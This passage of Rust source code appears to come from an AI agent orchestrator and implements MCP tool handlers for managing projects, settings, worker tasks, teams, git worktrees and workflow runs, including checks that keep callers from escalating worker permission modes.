            let note = args
                .get("note")
                .or_else(|| args.get("description"))
                .and_then(|v| v.as_str())
                .unwrap_or("")
                .to_string();
            let default_mode = orch
                .db
                .load_settings()
                .map(|s| s.default_worker_mode)
                .unwrap_or_else(|_| "auto".to_string());
            let p = orch.register_project(
                None,
                name,
                path,
                note,
                default_mode,
                None,
                String::new(),
            )?;
            let mut out = json!({
                "id": p.id,
                "name": p.name,
                "path": p.path
            });
            if !p.description.trim().is_empty() {
                out["note"] = json!(p.description);
            }
            Ok(ToolExecResult::mutation(serde_json::to_string_pretty(&out)?))
        }
        "update_project" => {
            reject_protected_control_plane_fields(
                args,
                PROTECTED_PROJECT_CONTROL_PLANE_FIELDS,
                "项目设置界面（Project Settings UI）",
            )?;
            let proj_key = args
                .get("project")
                .and_then(|v| v.as_str())
                .ok_or_else(|| anyhow::anyhow!("缺少 project"))?;
            let existing = orch
                .db
                .find_project_by_name_or_id(proj_key)?
                .ok_or_else(|| anyhow::anyhow!("找不到项目: {}", proj_key))?;
            if existing.is_builtin_workspace() {
                return Err(anyhow::anyhow!("内置通用工作区不可修改"));
            }
            let name = args
                .get("name")
                .and_then(|v| v.as_str())
                .map(|s| s.to_string())
                .unwrap_or(existing.name);
            let note = args
                .get("note")
                .or_else(|| args.get("description"))
                .and_then(|v| v.as_str())
                .map(|s| s.to_string())
                .unwrap_or(existing.description);
            let updated = orch.register_project(
                Some(existing.id),
                name,
                existing.path,
                note,
                existing.default_mode,
                existing.init_script,
                existing.default_instructions,
            )?;
            let mut out = json!({
                "id": updated.id,
                "name": updated.name,
                "path": updated.path
            });
            if !updated.description.trim().is_empty() {
                out["note"] = json!(updated.description);
            }
            Ok(ToolExecResult::mutation(serde_json::to_string_pretty(&out)?))
        }
        "delete_project" => {
            let proj_key = args
                .get("project")
                .and_then(|v| v.as_str())
                .ok_or_else(|| anyhow::anyhow!("缺少 project"))?;
            let existing = orch
                .db
                .find_project_by_name_or_id(proj_key)?
                .ok_or_else(|| anyhow::anyhow!("找不到项目: {}", proj_key))?;
            if existing.is_builtin_workspace() {
                return Err(anyhow::anyhow!("内置通用工作区不可删除"));
            }
            orch.delete_project(&existing.id)?;
            Ok(ToolExecResult::mutation(format!(
                "已移除项目「{}」({})。",
                existing.name, existing.path
            )))
        }
        "get_settings" => {
            let settings = orch.db.load_settings()?;
            let health = orch.check_health();
            Ok(ToolExecResult::query(serde_json::to_string_pretty(&json!({
                "settings": settings,
                "health": health
            }))?))
        }
        "update_settings" => {
            reject_protected_control_plane_fields(
                args,
                PROTECTED_SETTINGS_CONTROL_PLANE_FIELDS,
                "设置界面（Settings UI）",
            )?;
            let mut settings = orch.db.load_settings()?;
            let prev_master_provider = normalize_provider_id(&settings.master_provider);
            let mut master_model_changed: Option<String> = None;
            let mut changed_fields: Vec<&'static str> = Vec::new();

            if let Some(lang) = args
                .get("language")
                .or_else(|| args.get("locale"))
                .or_else(|| args.get("lang"))
                .and_then(|v| v.as_str())
            {
                settings.language = i18n::normalize_locale(lang).as_code().to_string();
                changed_fields.push("language");
            }
            if let Some(p) = args
                .get("default_worker_provider")
                .or_else(|| args.get("provider"))
                .and_then(|v| v.as_str())
            {
                settings.default_worker_provider = normalize_provider_id(p);
                changed_fields.push("default_worker_provider");
            }
            if let Some(p) = args.get("master_provider").and_then(|v| v.as_str()) {
                settings.master_provider = normalize_provider_id(p);
                changed_fields.push("master_provider");
            }
            if let Some(m) = args.get("master_model").and_then(|v| v.as_str()) {
                let trimmed = m.trim().to_string();
                if settings.master_model != trimmed {
                    settings.master_model = trimmed.clone();
                    master_model_changed = Some(trimmed);
                }
                changed_fields.push("master_model");
            }
            if let Some(m) = args.get("worker_model").and_then(|v| v.as_str()) {
                settings.worker_model = m.trim().to_string();
                changed_fields.push("worker_model");
            }
            if let Some(mins) = args.get("stall_timeout_minutes").and_then(|v| v.as_i64()) {
                settings.stall_timeout_minutes = mins.clamp(1, 120);
                changed_fields.push("stall_timeout_minutes");
            }
            if let Some(notif) = args.get("notifications_enabled").and_then(|v| v.as_bool()) {
                settings.notifications_enabled = notif;
                changed_fields.push("notifications_enabled");
            }
            if let Some(auto) = args
                .get("max_concurrent_workers_auto")
                .and_then(|v| v.as_bool())
            {
                settings.max_concurrent_workers_auto = auto;
                if auto {
                    settings.max_concurrent_workers =
                        crate::system_profile::SystemProfile::current()
                            .recommended_max_concurrent_workers;
                }
                changed_fields.push("max_concurrent_workers_auto");
            }
            if !settings.max_concurrent_workers_auto {
                if let Some(max_w) = args.get("max_concurrent_workers").and_then(|v| v.as_u64()) {
                    settings.max_concurrent_workers = (max_w as usize).clamp(
                        crate::scheduler::MIN_CONCURRENCY,
                        crate::scheduler::MAX_CONCURRENCY,
                    );
                    changed_fields.push("max_concurrent_workers");
                }
            } else if args.get("max_concurrent_workers_auto").is_none() {
                if let Some(max_w) = args.get("max_concurrent_workers").and_then(|v| v.as_u64()) {
                    settings.max_concurrent_workers_auto = false;
                    settings.max_concurrent_workers = (max_w as usize).clamp(
                        crate::scheduler::MIN_CONCURRENCY,
                        crate::scheduler::MAX_CONCURRENCY,
                    );
                    changed_fields.push("max_concurrent_workers");
                }
            }

            if changed_fields.is_empty() {
                return Err(anyhow::anyhow!(
                    "未提供任何可修改的配置字段（支持：language、master_provider、master_model、default_worker_provider、worker_model、stall_timeout_minutes、notifications_enabled、max_concurrent_workers、max_concurrent_workers_auto）"
                ));
            }

            let saved = orch.update_settings(settings)?;
            if prev_master_provider != normalize_provider_id(&saved.master_provider) {
                let orch_clone = Arc::clone(orch);
                orch.runtime.spawn(async move {
                    crate::master::drop_warm_master(&orch_clone).await;
                });
            } else if let Some(new_master_model) = master_model_changed {
                let orch_clone = Arc::clone(orch);
                orch.runtime.spawn(async move {
                    crate::master::sync_master_model(&orch_clone, &new_master_model).await;
                });
            }
            Ok(ToolExecResult::mutation(serde_json::to_string_pretty(&json!({
                "updated_fields": changed_fields,
                "settings": saved
            }))?))
        }
        "get_telemetry_summary" => {
            let since_ms = args.get("since_ms").and_then(|v| v.as_i64());
            let summary = orch.get_telemetry_summary(since_ms)?;
            Ok(ToolExecResult::query(serde_json::to_string_pretty(&summary)?))
        }
        "export_diagnostics" => {
            let result = orch.export_diagnostics()?;
            Ok(ToolExecResult::mutation(serde_json::to_string_pretty(&json!({
                "markdown_path": result.markdown_path,
                "json_path": result.json_path,
                "schema_version": result.bundle.database.schema_version,
                "total_runs": result.bundle.telemetry.total_runs,
                "total_tokens": result.bundle.telemetry.total_tokens,
                "recent_logs_count": result.bundle.recent_logs.len()
            }))?))
        }
        "list_available_models" => {
            let force = args
                .get("force_refresh")
                .and_then(|v| v.as_bool())
                .unwrap_or(false);
            let provider = args.get("provider").and_then(|v| v.as_str());
            let models = orch.list_models_for_provider(provider, force);
            Ok(ToolExecResult::query(serde_json::to_string_pretty(&models)?))
        }
        "dispatch_task" => {
            reject_protected_control_plane_fields(
                args,
                PROTECTED_TASK_EXEC_CONTROL_PLANE_FIELDS,
                "设置界面（Settings UI）",
            )?;
            let project = args
                .get("project")
                .and_then(|v| v.as_str())
                .unwrap_or("")
                .trim()
                .to_string();
            let title = args
                .get("title")
                .and_then(|v| v.as_str())
                .ok_or_else(|| anyhow::anyhow!("缺少 title"))?
                .to_string();
            let prompt = args
                .get("prompt")
                .and_then(|v| v.as_str())
                .ok_or_else(|| anyhow::anyhow!("缺少 prompt"))?
                .to_string();
            let isolation = args
                .get("isolation")
                .and_then(|v| v.as_str())
                .map(|s| s.to_string());
            // Control plane vs Orchestration plane separation:
            // MCP callers cannot specify or escalate permission `mode`; the user's
            // configured default worker permission policy (`auto` | `turbo`) is strictly inherited.
            let native_team = args
                .get("native_team")
                .and_then(|v| v.as_bool())
                .unwrap_or(false);
            let mode = None;
            let model = args
                .get("model")
                .and_then(|v| v.as_str())
                .map(|s| s.to_string());
            let provider = args
                .get("provider")
                .and_then(|v| v.as_str())
                .map(normalize_provider_id);
            let attachment_ids = parse_attachment_ids(args);
            let raw_deps: Vec<String> = args
                .get("depends_on")
                .and_then(|v| v.as_array())
                .map(|arr| {
                    arr.iter()
                        .filter_map(|x| x.as_str().map(|s| s.trim().to_string()))
                        .filter(|s| !s.is_empty())
                        .collect()
                })
                .unwrap_or_default();
            let mut depends_on = Vec::with_capacity(raw_deps.len());
            for raw_dep in raw_deps {
                depends_on.push(resolve_task_id(orch, &raw_dep)?);
            }
            let inherit_workdir_from = match args
                .get("inherit_workdir_from")
                .and_then(|v| v.as_str())
                .map(str::trim)
                .filter(|s| !s.is_empty())
            {
                Some(raw_up) => Some(resolve_task_id(orch, raw_up)?),
                None => None,
            };
            let workflow_run_id = args
                .get("workflow_run_id")
                .and_then(|v| v.as_str())
                .map(str::trim)
                .filter(|s| !s.is_empty())
                .map(str::to_string);
            let workflow_step_id = args
                .get("workflow_step_id")
                .and_then(|v| v.as_str())
                .map(str::trim)
                .filter(|s| !s.is_empty())
                .map(str::to_string);
            let continuation_goal = args
                .get("continuation_goal")
                .and_then(|v| v.as_str())
                .map(str::trim)
                .filter(|s| !s.is_empty())
                .map(str::to_string);
            let backlog_item_id = match args
                .get("backlog_item_id")
                .and_then(|v| v.as_str())
                .map(str::trim)
                .filter(|s| !s.is_empty())
            {
                Some(raw_bl) => Some(orch.backlog_service.resolve_item_id(raw_bl)?),
                None => None,
            };

            let task = orch.dispatch_task_with_options(
                DispatchTaskInput {
                    project_id: project,
                    title,
                    prompt,
                    isolation,
                    mode,
                    model,
                    provider,
                    attachment_ids,
                    depends_on,
                    allow_mode_escalation: false,
                    native_team,
                    team_id: None,
                    member_name: None,
                    share_workdir_from_task_id: None,
                    extra_dirs: vec![],
                    start_immediately: true,
                },
                TaskDispatchOptions {
                    inherit_workdir_from,
                    workflow_run_id,
                    workflow_step_id,
                    transient_handoff_prefix: None,
                },
            )?;
            let task_id = task.id.clone();
            let linked_backlog_item_id = if let Some(ref bl_id) = backlog_item_id {
                Some(
                    orch.backlog_service
                        .link_execution_and_start(
                            bl_id,
                            Some(&task_id),
                            None,
                            task.workflow_run_id.as_deref(),
                        )?
                        .id,
                )
            } else {
                None
            };
            if let Some(goal) = continuation_goal {
                let session_key = orch.active_master_session_key();
                orch.continuation.register_continuation_intent(
                    &session_key,
                    vec![task_id.clone()],
                    goal,
                );
                orch.emit_continuations_changed();
            }
            Ok(ToolExecResult::mutation(serde_json::to_string_pretty(&json!({
                "task_id": task.id,
                "project": task.project_name,
                "title": task.title,
                "status": task.status,
                "provider": task.provider,
                "isolation_type": task.isolation_type,
                "branch_name": task.branch_name,
                "workdir": task.workdir,
                "mode": task.mode,
                "linked_backlog_item_id": linked_backlog_item_id
            }))?)
            .with_dispatched_task(task_id))
        }
        "create_team" => {
            let title = args
                .get("title")
                .and_then(|v| v.as_str())
                .ok_or_else(|| anyhow::anyhow!("缺少 title"))?
                .to_string();
            let goal = args
                .get("goal")
                .and_then(|v| v.as_str())
                .unwrap_or("")
                .to_string();
            let max_handoff_rounds = args.get("max_handoff_rounds").and_then(|v| v.as_i64());
            let raw_members = args
                .get("members")
                .and_then(|v| v.as_array())
                .ok_or_else(|| anyhow::anyhow!("缺少 members 成员列表"))?;
            let mut members = Vec::with_capacity(raw_members.len());
            for item in raw_members {
                let member_name = item
                    .get("member_name")
                    .and_then(|v| v.as_str())
                    .ok_or_else(|| anyhow::anyhow!("成员缺少 member_name"))?
                    .to_string();
                let project = item
                    .get("project")
                    .and_then(|v| v.as_str())
                    .unwrap_or("")
                    .trim()
                    .to_string();
                let prompt = item
                    .get("prompt")
                    .and_then(|v| v.as_str())
                    .ok_or_else(|| anyhow::anyhow!("成员 {} 缺少 prompt", member_name))?
                    .to_string();
                let title_opt = item.get("title").and_then(|v| v.as_str()).map(str::to_string);
                let provider = item
                    .get("provider")
                    .and_then(|v| v.as_str())
                    .map(normalize_provider_id);
                let model = item.get("model").and_then(|v| v.as_str()).map(str::to_string);
                let isolation = item
                    .get("isolation")
                    .and_then(|v| v.as_str())
                    .map(str::to_string);
                let share_workdir_with = item
                    .get("share_workdir_with")
                    .and_then(|v| v.as_str())
                    .map(str::to_string);
                let native_team = item
                    .get("native_team")
                    .and_then(|v| v.as_bool())
                    .unwrap_or(false);
                let start_immediately = item
                    .get("start_immediately")
                    .and_then(|v| v.as_bool())
                    .unwrap_or(true);
                let depends_on_members: Vec<String> = item
                    .get("depends_on_members")
                    .and_then(|v| v.as_array())
                    .map(|arr| {
                        arr.iter()
                            .filter_map(|x| x.as_str().map(str::to_string))
                            .collect()
                    })
                    .unwrap_or_default();

                members.push(CreateTeamMemberInput {
                    member_name,
                    project,
                    title: title_opt,
                    prompt,
                    provider,
                    model,
                    isolation,
                    share_workdir_with,
                    native_team,
                    start_immediately,
                    depends_on_members,
                });
            }

            let continuation_goal = args
                .get("continuation_goal")
                .and_then(|v| v.as_str())
                .map(str::trim)
                .filter(|s| !s.is_empty())
                .map(str::to_string);
            let backlog_item_id = match args
                .get("backlog_item_id")
                .and_then(|v| v.as_str())
                .map(str::trim)
                .filter(|s| !s.is_empty())
            {
                Some(raw_bl) => Some(orch.backlog_service.resolve_item_id(raw_bl)?),
                None => None,
            };
            let detail = orch.create_team(CreateTeamInput {
                title,
                goal,
                max_handoff_rounds,
                members,
            })?;
            let team_entity_id = format!("team:{}", detail.team.id);
            let linked_backlog_item_id = if let Some(ref bl_id) = backlog_item_id {
                Some(
                    orch.backlog_service
                        .link_execution_and_start(bl_id, None, Some(&detail.team.id), None)?
                        .id,
                )
            } else {
                None
            };
            if let Some(goal_text) = continuation_goal {
                let session_key = orch.active_master_session_key();
                orch.continuation.register_continuation_intent(
                    &session_key,
                    vec![team_entity_id.clone()],
                    goal_text,
                );
                orch.emit_continuations_changed();
            }
            let res = ToolExecResult::mutation(serde_json::to_string_pretty(&json!({
                "team_id": detail.team.id,
                "title": detail.team.title,
                "status": detail.team.status,
                "max_handoff_rounds": detail.team.max_handoff_rounds,
                "linked_backlog_item_id": linked_backlog_item_id,
                "members": detail.members.iter().map(|m| json!({
                    "task_id": m.id,
                    "member_name": m.member_name,
                    "project": m.project_name,
                    "provider": m.provider,
                    "mode": m.mode,
                    "status": m.status,
                    "workdir": m.workdir,
                    "isolation_type": m.isolation_type
                })).collect::<Vec<_>>()
            }))?)
            .with_dispatched_task(team_entity_id);
            Ok(res)
        }
        "get_team_detail" => {
            let team_id = args
                .get("team_id")
                .and_then(|v| v.as_str())
                .ok_or_else(|| anyhow::anyhow!("缺少 team_id"))?;
            let detail = orch.get_team_detail(team_id)?;
            Ok(ToolExecResult::query(serde_json::to_string_pretty(&detail)?))
        }
        "post_team_message" => {
            let team_id = args
                .get("team_id")
                .and_then(|v| v.as_str())
                .ok_or_else(|| anyhow::anyhow!("缺少 team_id"))?;
            let content = args
                .get("content")
                .and_then(|v| v.as_str())
                .ok_or_else(|| anyhow::anyhow!("缺少 content"))?;
            let mentions: Vec<String> = args
                .get("mentions")
                .and_then(|v| v.as_array())
                .map(|arr| {
                    arr.iter()
                        .filter_map(|x| x.as_str().map(str::to_string))
                        .collect()
                })
                .unwrap_or_default();
            let continuation_goal = args
                .get("continuation_goal")
                .and_then(|v| v.as_str())
                .map(str::trim)
                .filter(|s| !s.is_empty())
                .map(str::to_string);
            let msg = orch.post_team_message(team_id, None, "master", &mentions, content, false, &[])?;
            let team_entity_id = format!("team:{}", team_id);
            if let Some(goal_text) = continuation_goal {
                let session_key = orch.active_master_session_key();
                orch.continuation.register_continuation_intent(
                    &session_key,
                    vec![team_entity_id.clone()],
                    goal_text,
                );
                orch.emit_continuations_changed();
            }
            let res = ToolExecResult::mutation(serde_json::to_string_pretty(&msg)?);
            if !msg.mentions.is_empty() {
                Ok(res.with_dispatched_task(team_entity_id))
            } else {
                Ok(res.with_touched_task(team_entity_id))
            }
        }
        "disband_team" => {
            let team_id = args
                .get("team_id")
                .and_then(|v| v.as_str())
                .ok_or_else(|| anyhow::anyhow!("缺少 team_id"))?;
            let team = orch.disband_team(team_id)?;
            Ok(ToolExecResult::mutation(serde_json::to_string_pretty(&team)?))
        }
        "list_tasks" => {
            let include_archived = args
                .get("include_archived")
                .and_then(|v| v.as_bool())
                .unwrap_or(false);
            let status_filter = args.get("status").and_then(|v| v.as_str());
            let project_filter = args.get("project").and_then(|v| v.as_str());

            let tasks = orch.db.list_tasks(include_archived)?;
            let filtered: Vec<Value> = tasks
                .into_iter()
                .filter(|t| {
                    if t.team_id.is_some() {
                        return false;
                    }
                    if let Some(st) = status_filter {
                        if t.status != st {
                            return false;
                        }
                    }
                    if let Some(pf) = project_filter {
                        if !task_matches_project_filter(&t.project_id, &t.project_name, pf) {
                            return false;
                        }
                    }
                    true
                })
                .map(|t| {
                    json!({
                        "task_id": t.id,
                        "project": t.project_name,
                        "title": t.title,
                        "status": t.status,
                        "mode": t.mode,
                        "provider": t.provider,
                        "isolation_type": t.isolation_type,
                        "branch_name": t.branch_name,
                        "latest_step": t.latest_step_text,
                        "waiting_reason": t.waiting_reason,
                        "error_message": t.error_message,
                        "diff": format!("{} files (+{} -{})", t.diff_files_count, t.diff_additions, t.diff_deletions)
                    })
                })
                .collect();
            let teams: Vec<Value> = orch
                .db
                .list_teams(24)
                .unwrap_or_default()
                .into_iter()
                .filter(|team| include_archived || !team.is_disbanded())
                .filter_map(|team| {
                    let members = orch.db.list_tasks_for_team(&team.id).unwrap_or_default();
                    if let Some(pf) = project_filter {
                        let matches_project = members.iter().any(|m| {
                            task_matches_project_filter(&m.project_id, &m.project_name, pf)
                        });
                        if !matches_project {
                            return None;
                        }
                    }
                    if let Some(st) = status_filter {
                        let matches_status = match (TaskStatus::parse(st), TeamStatus::parse(st)) {
                            (Some(TaskStatus::Running), _) => {
                                !team.is_disbanded()
                                    && members.iter().any(Task::is_running_or_queued)
                            }
                            (Some(TaskStatus::Done), _) => team.has_status(TeamStatus::Completed),
                            (_, Some(TeamStatus::Active)) => !team.is_disbanded(),
                            (_, Some(team_st)) => team.has_status(team_st),
                            _ => team.status == st,
                        };
                        if !matches_status {
                            return None;
                        }
                    }
                    let member_summaries: Vec<Value> = members
                        .into_iter()
                        .map(|m| {
                            json!({
                                "member_name": m.member_name,
                                "task_id": m.id,
                                "project": m.project_name,
                                "provider": m.provider,
                                "status": m.status,
                                "latest_step": m.latest_step_text,
                            })
                        })
                        .collect();
                    Some(json!({
                        "team_id": team.id,
                        "title": team.title,
                        "status": team.status,
                        "rounds": format!("{}/{}", team.handoff_rounds_used, team.max_handoff_rounds),
                        "members": member_summaries,
                    }))
                })
                .collect();

            let payload = json!({
                "standalone_tasks": filtered,
                "teams": teams,
            });
            Ok(ToolExecResult::query(serde_json::to_string_pretty(&payload)?))
        }
        "get_task_detail" => {
            let raw_id = args
                .get("task_id")
                .and_then(|v| v.as_str())
                .ok_or_else(|| anyhow::anyhow!("缺少 task_id"))?;
            let task_id = resolve_task_id(orch, raw_id)?;
            let task = orch
                .db
                .get_task(&task_id)?
                .ok_or_else(|| anyhow::anyhow!("找不到任务"))?;
            let events = orch.db.list_task_events(&task_id, 16)?;
            let latest_agent_reply = events
                .iter()
                .rev()
                .find(|e| e.step_type.as_deref() == Some("agent_response"))
                .map(|e| truncate_task_detail_summary(&e.content, 1200));
            let recent_steps: Vec<String> = events
                .into_iter()
                .map(|e| {
                    let is_reply = e.step_type.as_deref() == Some("agent_response");
                    let tag = if is_reply {
                        "agent_response"
                    } else {
                        e.event_type.as_str()
                    };
                    let limit = if is_reply { 800 } else { 320 };
                    format!(
                        "[{}] {}",
                        tag,
                        e.content.chars().take(limit).collect::<String>()
                    )
                })
                .collect();
            let final_summary = task
                .final_summary
                .as_deref()
                .map(|s| truncate_task_detail_summary(s, TASK_DETAIL_SUMMARY_MAX_CHARS));
            Ok(ToolExecResult::query(serde_json::to_string_pretty(&json!({
                "task_id": task.id,
                "project": task.project_name,
                "title": task.title,
                "status": task.status,
                "mode": task.mode,
                "provider": task.provider,
                "isolation_type": task.isolation_type,
                "branch_name": task.branch_name,
                "workdir": task.workdir,
                "latest_step": task.latest_step_text,
                "latest_agent_reply": latest_agent_reply,
                "waiting_reason": task.waiting_reason,
                "error_message": task.error_message,
                "final_summary": final_summary,
                "recent_steps": recent_steps
            }))?)
            .with_touched_task(task_id))
        }
        "send_to_task" => {
            reject_protected_control_plane_fields(
                args,
                PROTECTED_TASK_EXEC_CONTROL_PLANE_FIELDS,
                "设置界面（Settings UI）",
            )?;
            let raw_id = args
                .get("task_id")
                .and_then(|v| v.as_str())
                .ok_or_else(|| anyhow::anyhow!("缺少 task_id"))?;
            let task_id = resolve_task_id(orch, raw_id)?;
            let message = args
                .get("message")
                .and_then(|v| v.as_str())
                .ok_or_else(|| anyhow::anyhow!("缺少 message"))?
                .to_string();
            let model = args
                .get("model")
                .and_then(|v| v.as_str())
                .map(|s| s.to_string());
            let provider = args
                .get("provider")
                .and_then(|v| v.as_str())
                .map(normalize_provider_id);
            let attachment_ids = parse_attachment_ids(args);
            let continuation_goal = args
                .get("continuation_goal")
                .and_then(|v| v.as_str())
                .map(str::trim)
                .filter(|s| !s.is_empty())
                .map(str::to_string);
            let task = orch.send_to_task(
                &task_id,
                message,
                None,
                model,
                provider,
                false,
                attachment_ids,
            )?;
            let dispatched_id = task.id.clone();
            if let Some(goal_text) = continuation_goal {
                let session_key = orch.active_master_session_key();
                orch.continuation.register_continuation_intent(
                    &session_key,
                    vec![dispatched_id.clone()],
                    goal_text,
                );
                orch.emit_continuations_changed();
            }
            Ok(ToolExecResult::mutation(serde_json::to_string_pretty(&json!({
                "task_id": task.id,
                "project": task.project_name,
                "title": task.title,
                "status": task.status,
                "mode": task.mode,
                "provider": task.provider,
                "message": "已向子 Agent 发送指令并恢复执行"
            }))?)
            .with_dispatched_task(dispatched_id))
        }
        "get_task_diff" => {
            let raw_id = args
                .get("task_id")
                .and_then(|v| v.as_str())
                .ok_or_else(|| anyhow::anyhow!("缺少 task_id"))?;
            let task_id = resolve_task_id(orch, raw_id)?;
            let diff = orch.get_task_diff(&task_id)?;
            let preview_diff: String = diff.raw_diff.chars().take(6000).collect();
            Ok(ToolExecResult::query(serde_json::to_string_pretty(&json!({
                "branch": diff.branch,
                "files": diff.files,
                "total_additions": diff.total_additions,
                "total_deletions": diff.total_deletions,
                "diff_preview": preview_diff
            }))?)
            .with_touched_task(task_id))
        }
        "stop_task" => {
            let raw_id = args
                .get("task_id")
                .and_then(|v| v.as_str())
                .ok_or_else(|| anyhow::anyhow!("缺少 task_id"))?;
            let task_id = resolve_task_id(orch, raw_id)?;
            orch.stop_task(&task_id)?;
            Ok(ToolExecResult::mutation(format!("任务 {} 已停止。", task_id))
                .with_touched_task(task_id))
        }
        "merge_task_worktree" => {
            let raw_id = args
                .get("task_id")
                .and_then(|v| v.as_str())
                .ok_or_else(|| anyhow::anyhow!("缺少 task_id"))?;
            let task_id = resolve_task_id(orch, raw_id)?;
            let res = orch.merge_task_worktree(&task_id)?;
            Ok(ToolExecResult::mutation(serde_json::to_string_pretty(&res)?)
                .with_touched_task(task_id))
        }
        "cleanup_task_worktree" => {
            let raw_id = args
                .get("task_id")
                .and_then(|v| v.as_str())
                .ok_or_else(|| anyhow::anyhow!("缺少 task_id"))?;
            let task_id = resolve_task_id(orch, raw_id)?;
            let del_br = args
                .get("delete_branch")
                .and_then(|v| v.as_bool())
                .unwrap_or(true);
            let msg = orch.cleanup_task_worktree(&task_id, del_br)?;
            Ok(ToolExecResult::mutation(msg))
        }
        "archive_task" => {
            let raw_id = args
                .get("task_id")
                .and_then(|v| v.as_str())
                .ok_or_else(|| anyhow::anyhow!("缺少 task_id"))?;
            let task_id = resolve_task_id(orch, raw_id)?;
            orch.archive_task(&task_id)?;
            Ok(ToolExecResult::mutation(format!("任务 {} 已归档。", task_id)))
        }
        "unarchive_task" => {
            let raw_id = args
                .get("task_id")
                .and_then(|v| v.as_str())
                .ok_or_else(|| anyhow::anyhow!("缺少 task_id"))?;
            let task_id = resolve_task_id(orch, raw_id)?;
            orch.unarchive_task(&task_id)?;
            Ok(ToolExecResult::mutation(format!(
                "任务 {} 已取消归档。",
                task_id
            )))
        }
        "archive_completed_tasks" => {
            let project_filter = args.get("project").and_then(|v| v.as_str());
            let tasks = orch.db.list_tasks(false)?;
            let mut archived_ids = Vec::new();
            for t in tasks {
                if t.team_id.is_some() || !t.has_status(TaskStatus::Done) {
                    continue;
                }
                if let Some(pf) = project_filter {
                    if !task_matches_project_filter(&t.project_id, &t.project_name, pf) {
                        continue;
                    }
                }
                if orch.archive_task(&t.id).is_ok() {
                    archived_ids.push(t.id);
                }
            }
            Ok(ToolExecResult::mutation(serde_json::to_string_pretty(&json!({
                "archived_count": archived_ids.len(),
                "task_ids": archived_ids
            }))?))
        }
        "delete_task" => {
            let raw_id = args
                .get("task_id")
                .and_then(|v| v.as_str())
                .ok_or_else(|| anyhow::anyhow!("缺少 task_id"))?;
            let task_id = resolve_task_id(orch, raw_id)?;
            orch.delete_task(&task_id)?;
            Ok(ToolExecResult::mutation(format!(
                "已永久删除任务 {}。",
                task_id
            )))
        }
        "open_in_ide" | "open_in_terminal" => {
            let target = args
                .get("target")
                .and_then(|v| v.as_str())
                .ok_or_else(|| anyhow::anyhow!("缺少 target"))?
                .trim();
            let mut touched_tid: Option<String> = None;
            let resolved_path = if let Ok(tid) = resolve_task_id(orch, target) {
                touched_tid = Some(tid.clone());
                orch.db
                    .get_task(&tid)?
                    .ok_or_else(|| anyhow::anyhow!("找不到任务"))?
                    .workdir
            } else if let Some(proj) = orch.db.find_project_by_name_or_id(target)? {
                proj.path
            } else {
                return Err(anyhow::anyhow!("找不到匹配的任务或项目: {}", target));
            };
            let msg = if name == "open_in_ide" {
                orch.open_path_in_ide(&resolved_path)?;
                format!("已在外部 IDE 中打开：{}", resolved_path)
            } else {
                orch.open_path_in_terminal(&resolved_path)?;
                format!("已在外置终端中打开：{}", resolved_path)
            };
            let mut res = ToolExecResult::mutation(msg);
            if let Some(tid) = touched_tid {
                res = res.with_touched_task(tid);
            }
            Ok(res)
        }
        "recall_past_sessions" => {
            let query = args
                .get("query")
                .and_then(|v| v.as_str())
                .map(str::trim)
                .filter(|s| !s.is_empty());
            let limit = args
                .get("limit")
                .and_then(|v| v.as_u64())
                .map(|n| n as usize)
                .unwrap_or(5);
            let sessions = orch.db.recall_archived_master_sessions(query, limit)?;
            let mut result = ToolExecResult::query(serde_json::to_string_pretty(&json!({
                "query": query.unwrap_or(""),
                "count": sessions.len(),
                "sessions": sessions
            }))?);
            if !sessions.is_empty() {
                result = result.with_card(json!({
                    "type": "sessions",
                    "query": query.unwrap_or(""),
                    "sessions": sessions
                }));
            }
            Ok(result)
        }
        "restore_past_session" => {
            let sid = args
                .get("session_id")
                .and_then(|v| v.as_str())
                .map(str::trim)
                .filter(|s| !s.is_empty())
                .ok_or_else(|| anyhow::anyhow!("缺少 session_id"))?;
            let (restored, message_count) = orch.restore_past_session_from_mcp(sid)?;
            Ok(ToolExecResult::mutation(serde_json::to_string_pretty(
                &json!({
                    "restored": true,
                    "session_id": restored.id,
                    "title": restored.title,
                    "message_count": message_count
                }),
            )?))
        }
        "start_workflow_run" => {
            let project = args
                .get("project")
                .and_then(|v| v.as_str())
                .ok_or_else(|| anyhow::anyhow!("缺少 project"))?;
            let goal = args
                .get("goal")
                .and_then(|v| v.as_str())
                .ok_or_else(|| anyhow::anyhow!("缺少 goal"))?;
            let raw_steps = args
                .get("steps")
                .and_then(|v| v.as_array())
                .ok_or_else(|| anyhow::anyhow!("缺少 steps"))?;
            let mut specs = Vec::with_capacity(raw_steps.len());
            for item in raw_steps {
                let name = item
                    .get("name")
                    .and_then(|v| v.as_str())
                    .ok_or_else(|| anyhow::anyhow!("步骤缺少 name"))?
                    .to_string();
                let kind_raw = item
                    .get("kind")
                    .and_then(|v| v.as_str())
                    .ok_or_else(|| anyhow::anyhow!("步骤缺少 kind"))?;
                let kind = WorkflowStepKind::from_str_lossy(kind_raw);
                let on_failure = item
                    .get("on_failure")
                    .and_then(|v| v.as_str())
                    .map(WorkflowFailurePolicy::from_str_lossy)
                    .unwrap_or_default();
                let irreversible = item
                    .get("irreversible")
                    .and_then(|v| v.as_bool())
                    .unwrap_or(false);
                specs.push(WorkflowStepSpec {
                    name,
                    kind,
                    linked_task_id: None,
                    linked_team_id: None,
                    on_failure,
                    max_retries: None,
                    command: None,
                    irreversible,
                    summary: None,
                });
            }
            let session_key = orch.active_master_session_key();
            let run = orch
                .start_workflow_run(project, Some(&session_key), goal, specs, None)
                .map_err(|e| anyhow::anyhow!(e))?;
            Ok(ToolExecResult::mutation(serde_json::to_string_pretty(&run)?))
        }
        "list_workflow_runs" => {
            let project_filter = match args
                .get("project")
                .and_then(|v| v.as_str())
                .map(str::trim)
                .filter(|s| !s.is_empty())
            {
                Some(key) => {
                    let resolved = orch
                        .db
                        .find_project_by_name_or_id(key)?
                        .map(|p| p.id)
                        .unwrap_or_else(|| key.to_string());
                    Some(resolved)
                }
                None => None,
            };
            let runs = orch
                .list_workflow_runs(project_filter.as_deref())
                .map_err(|e| anyhow::anyhow!(e))?;
            Ok(ToolExecResult::query(serde_json::to_string_pretty(&runs)?))
        }
        "advance_workflow_step" => {
            let run_id = args
                .get("workflow_run_id")
                .and_then(|v| v.as_str())
                .ok_or_else(|| anyhow::anyhow!("缺少 workflow_run_id"))?;
            let step_index = args
                .get("step_index")
                .and_then(|v| v.as_u64())
                .ok_or_else(|| anyhow::anyhow!("缺少 step_index"))?
                as usize;
            let outcome_raw = args
                .get("outcome")
                .and_then(|v| v.as_str())
                .ok_or_else(|| anyhow::anyhow!("缺少 outcome"))?;
            let outcome = match outcome_raw.trim().to_ascii_lowercase().as_str() {
